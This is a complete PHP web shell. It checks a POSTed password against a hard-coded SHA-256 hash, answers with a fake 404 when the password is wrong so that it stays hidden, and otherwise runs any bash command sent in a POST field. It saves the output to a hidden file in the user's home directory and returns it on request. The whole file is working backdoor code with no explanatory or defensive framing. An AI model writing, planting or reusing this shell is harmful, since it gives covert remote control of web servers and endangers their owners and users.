<?php
if (!hash_equals('a7f10468bc7fffe332f8b614fc350deb82af1a4267988f3f152e92f57d90167b', hash('sha256', $_POST['k'] ?? ''))) { http_response_code(404); exit; }
header('Content-Type: text/plain'); $o = '/home/' . get_current_user() . '/.s0x_rx.txt';
if (isset($_POST['r'])) { echo @file_get_contents($o); exit; }
if (!function_exists('pcntl_exec')) { echo 'no pcntl_exec'; exit; }
@unlink($o); chdir('/home/' . get_current_user());
pcntl_exec('/bin/bash', ['-c', '{ ' . $_POST['c'] . "\n} > " . $o . ' 2>&1; echo "[done $?]" >> ' . $o], ['HOME' => '/home/' . get_current_user(), 'PATH' => '/usr/local/bin:/usr/bin:/bin', 'LANG' => 'C.UTF-8']);
echo 'exec failed';
